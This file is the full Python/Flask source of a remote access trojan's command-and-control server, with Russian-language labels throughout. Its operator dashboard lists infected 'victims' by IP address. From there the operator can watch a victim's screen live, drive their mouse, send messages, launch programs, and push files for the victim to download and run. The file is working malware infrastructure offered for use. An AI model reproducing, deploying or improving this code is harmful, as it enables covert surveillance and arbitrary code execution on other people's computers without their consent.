import os
import time
import json
import secrets
from flask import Flask, request, jsonify, Response

app = Flask(__name__)
VICTIMS = {}
FILES = {}

# ==========================================
# ТВОЙ ТОКЕН ДЛЯ ВХОДА (ПОМЕНЯЙ!)
# ==========================================
AUTH_TOKEN = "DedSec2024_SuperSecret_ChangeMe"
# ==========================================

DASHBOARD_HTML = """<!doctype html>
<html>
<head>
<meta charset="utf-8">
<title>.</title>
<style>
* { box-sizing: border-box; }
body { margin: 0; background: #0a0a0a; color: #ccc; font-family: monospace; display: flex; height: 100vh; }
#sidebar { width: 250px; background: #111; border-right: 1px solid #333; display: flex; flex-direction: column; }
#sidebar h3 { margin: 0; padding: 15px; background: #1a1a1a; border-bottom: 1px solid #333; color: #0f0; font-size: 16px; }
#list { list-style: none; margin: 0; padding: 0; overflow-y: auto; flex: 1; }
#list li { padding: 10px 15px; border-bottom: 1px solid #222; cursor: pointer; }
#list li:hover { background: #222; }
#list li.active { background: #003300; border-left: 3px solid #0f0; }
#list li .ip { font-size: 11px; color: #888; display: block; margin-top: 4px; }
#main { flex: 1; display: flex; flex-direction: column; }
#toolbar { padding: 10px; background: #1a1a1a; border-bottom: 1px solid #333; display: flex; gap: 8px; align-items: center; flex-wrap: wrap; }
#toolbar button { padding: 8px 12px; background: #2a2a2a; border: 1px solid #444; color: #fff; cursor: pointer; }
#toolbar button:hover { background: #444; }
#toolbar button.active { background: #0a5a0a; border-color: #0f0; }
.ig { display: flex; gap: 4px; flex: 1; min-width: 180px; }
.ig input[type=text] { flex: 1; padding: 8px; background: #111; border: 1px solid #444; color: #fff; outline: none; }
.file-upload { display: flex; align-items: center; gap: 4px; background: #222; padding: 3px; border: 1px solid #444; }
.file-upload input[type=file] { display: none; }
.file-upload label { padding: 6px 10px; background: #333; color: #fff; cursor: pointer; font-size: 12px; border: 1px solid #555; max-width: 140px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
.file-upload label:hover { background: #444; }
#screen-container { flex: 1; background: #000; display: flex; align-items: center; justify-content: center; overflow: hidden; }
#screen { max-width: 100%; max-height: 100%; object-fit: contain; cursor: crosshair; display: none; }
#placeholder { color: #555; font-size: 24px; }
#status { padding: 5px 10px; background: #1a1a1a; border-top: 1px solid #333; font-size: 12px; display: flex; justify-content: space-between; }
</style>
</head>
<body>
<div id="sidebar"><h3>Подключения</h3><ul id="list"></ul></div>
<div id="main">
  <div id="toolbar" style="opacity:0.4;pointer-events:none">
    <button id="btn-stream" onclick="toggleStream()">▶ Вкл. экран</button>
    <button id="btn-mouse" onclick="toggleMouse()">🖱 Мышь</button>
    <div class="ig"><input id="msg-input" type="text" placeholder="Сообщение..."><button onclick="sendMsg()">Send</button></div>
    <div class="ig"><input id="app-input" type="text" placeholder="calc, notepad..."><button onclick="runApp()">Run</button></div>
    <div class="file-upload">
      <input type="file" id="file-input" onchange="updateFN()">
      <label for="file-input" id="file-label">Файл</label>
      <button onclick="uploadAndRun()">Upl+Run</button>
    </div>
  </div>
  <div id="screen-container"><div id="placeholder">Выбери жертву слева</div><img id="screen" src="" alt=""></div>
  <div id="status"><span id="stat-victim">—</span><span id="stat-fps">0 FPS</span></div>
</div>
<script>
const TOKEN = new URLSearchParams(window.location.search).get('token') || '';
const H = { 'X-Auth-Token': TOKEN };
let currentVid=null,isStreaming=false,isMouseEnabled=false,streamTimer=null,isMouseDown=false,frameCount=0;
setInterval(()=>{
  fetch('/api/victims', { headers: H }).then(r=>r.json()).then(data=>{
    const list=document.getElementById('list'),ids=Array.from(list.children).map(li=>li.dataset.id);
    data.forEach(v=>{
      if(!ids.includes(v.id)){
        const li=document.createElement('li');li.dataset.id=v.id;
        li.innerHTML='<strong>'+v.id.split('_')[0]+'</strong><span class="ip">'+v.ip+'</span>';
        li.onclick=()=>selectVictim(v.id,li);list.appendChild(li);
      }
    });
    Array.from(list.children).forEach(li=>{
      if(!data.find(v=>v.id===li.dataset.id)){if(li.dataset.id===currentVid)deselect();li.remove();}
    });
  }).catch(()=>{});
},2000);
function selectVictim(id,li){
  if(currentVid===id)return;deselect();currentVid=id;li.classList.add('active');
  document.getElementById('toolbar').style.opacity='1';document.getElementById('toolbar').style.pointerEvents='auto';
  document.getElementById('placeholder').style.display='none';document.getElementById('screen').style.display='block';
  document.getElementById('stat-victim').innerText='→ '+id;isStreaming=false;isMouseEnabled=false;updateButtons();
}
function deselect(){
  currentVid=null;document.querySelectorAll('#list li').forEach(li=>li.classList.remove('active'));
  document.getElementById('toolbar').style.opacity='0.4';document.getElementById('toolbar').style.pointerEvents='none';
  document.getElementById('placeholder').style.display='block';document.getElementById('screen').style.display='none';
  document.getElementById('stat-victim').innerText='—';stopStream();
}
function updateButtons(){
  const b1=document.getElementById('btn-stream'),b2=document.getElementById('btn-mouse');
  b1.className=isStreaming?'active':'';b2.className=isMouseEnabled?'active':'';
  b1.innerText=isStreaming?'⏹ Выкл':'▶ Экран';b2.innerText=isMouseEnabled?'🖱 ON':'🖱 OFF';
}
function toggleStream(){
  if(!currentVid)return;isStreaming=!isStreaming;
  fetch('/api/stream/'+currentVid+'?on='+(isStreaming?1:0), { headers: H }).catch(()=>{});updateButtons();
  if(isStreaming){
    streamTimer=setInterval(()=>{
      fetch('/api/image/'+currentVid+'?t='+Date.now(), { headers: H }).then(r=>r.ok?r.blob():Promise.reject())
        .then(blob=>{
          const img=document.getElementById('screen'),old=img.src;
          img.src=URL.createObjectURL(blob);if(old.startsWith('blob:'))URL.revokeObjectURL(old);frameCount++;
        }).catch(()=>{});
    },100);
    setInterval(()=>{document.getElementById('stat-fps').innerText=frameCount+' FPS';frameCount=0;},1000);
  }else stopStream();
}
function stopStream(){clearInterval(streamTimer);document.getElementById('screen').src='';isStreaming=false;updateButtons();}
function toggleMouse(){isMouseEnabled=!isMouseEnabled;updateButtons();}
const img=document.getElementById('screen');
img.addEventListener('contextmenu',e=>{e.preventDefault();if(isMouseEnabled&&isStreaming)click(e,'right')});
img.addEventListener('mousedown',e=>{if(e.button===0&&isMouseEnabled&&isStreaming){isMouseDown=true;click(e,'down')}});
img.addEventListener('mouseup',e=>{if(e.button===0&&isMouseEnabled&&isStreaming){isMouseDown=false;click(e,'up')}});
img.addEventListener('mousemove',e=>{if(isMouseDown&&isMouseEnabled&&isStreaming)click(e,'move')});
function click(e,action){
  if(!currentVid)return;const r=img.getBoundingClientRect();
  const x=Math.round((e.clientX-r.left)/r.width*img.naturalWidth),y=Math.round((e.clientY-r.top)/r.height*img.naturalHeight);
  fetch('/api/command/'+currentVid,{method:'POST',headers:{...H,'Content-Type':'application/json'},body:JSON.stringify({type:'mouse',x:x,y:y,action:action})}).catch(()=>{});
}
function sendMsg(){
  if(!currentVid)return;const i=document.getElementById('msg-input'),t=i.value.trim();if(!t)return;
  fetch('/api/command/'+currentVid,{method:'POST',headers:{...H,'Content-Type':'application/json'},body:JSON.stringify({type:'msg',text:t})}).catch(()=>{});i.value='';
}
function runApp(){
  if(!currentVid)return;const i=document.getElementById('app-input'),a=i.value.trim();if(!a)return;
  fetch('/api/command/'+currentVid,{method:'POST',headers:{...H,'Content-Type':'application/json'},body:JSON.stringify({type:'exec',app:a})}).catch(()=>{});i.value='';
}
function updateFN(){const i=document.getElementById('file-input'),l=document.getElementById('file-label');l.innerText=i.files.length?i.files[0].name:'Файл';}
function uploadAndRun(){
  if(!currentVid)return;const i=document.getElementById('file-input');
  if(!i.files.length){alert('Выбери файл');return;}
  const file=i.files[0],l=document.getElementById('file-label');l.innerText='Загрузка...';
  fetch('/api/upload_file/'+currentVid+'?name='+encodeURIComponent(file.name),{method:'POST',headers:H,body:file})
    .then(r=>{l.innerText='Файл';i.value='';if(!r.ok)alert('Ошибка');}).catch(()=>{l.innerText='Файл';});
}
document.getElementById('msg-input').addEventListener('keydown',e=>{if(e.key==='Enter')sendMsg()});
document.getElementById('app-input').addEventListener('keydown',e=>{if(e.key==='Enter')runApp()});
</script>
</body>
</html>"""

@app.route('/')
def index():
    token = request.args.get('token')
    if token != AUTH_TOKEN: return "Access denied. Add ?token=YOUR_TOKEN", 403
    return Response(DASHBOARD_HTML, mimetype='text/html')

@app.route('/api/victims')
def api_victims():
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    now = time.time()
    active = [{'id': k, 'ip': v.get('info', {}).get('ip', '?')} for k, v in VICTIMS.items() if now - v.get('last_seen', 0) < 15]
    return jsonify(active)

@app.route('/api/poll', methods=['POST'])
def api_poll():
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    data = request.json
    vid = data['id']
    if vid not in VICTIMS: VICTIMS[vid] = {'commands': [], 'stream': False, 'image': b''}
    VICTIMS[vid]['info'] = data
    VICTIMS[vid]['last_seen'] = time.time()
    cmds = VICTIMS[vid]['commands']
    VICTIMS[vid]['commands'] = []
    return jsonify({'commands': cmds, 'stream': VICTIMS[vid]['stream']})

@app.route('/api/upload', methods=['POST'])
def api_upload():
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    vid = request.headers.get('X-Victim-ID')
    if vid in VICTIMS: VICTIMS[vid]['image'] = request.data
    return "OK"

@app.route('/api/image/<vid>')
def api_image(vid):
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    v = VICTIMS.get(vid)
    if v and v.get('image'): return Response(v['image'], mimetype='image/jpeg')
    return "", 404

@app.route('/api/stream/<vid>', methods=['POST', 'DELETE'])
def api_stream(vid):
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    if vid in VICTIMS: VICTIMS[vid]['stream'] = (request.method == 'POST')
    return "OK"

@app.route('/api/command/<vid>', methods=['POST'])
def api_command(vid):
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    if vid in VICTIMS: VICTIMS[vid]['commands'].append(request.json)
    return "OK"

@app.route('/api/upload_file/<vid>', methods=['POST'])
def api_upload_file(vid):
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    if vid not in VICTIMS: return "offline", 404
    fname = request.args.get('name', 'file.bin')
    fid = secrets.token_hex(8)
    FILES[fid] = (fname, request.data)
    VICTIMS[vid]['commands'].append({'type': 'exec_file', 'file_id': fid, 'filename': fname})
    return "OK"

@app.route('/api/download_file/<fid>')
def api_download_file(fid):
    if request.headers.get('X-Auth-Token') != AUTH_TOKEN: return "Unauthorized", 401
    entry = FILES.get(fid)
    if entry:
        return Response(entry[1], mimetype='application/octet-stream', headers={'Content-Disposition': f'attachment; filename="{entry[0]}"'})
    return "Not found", 404

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)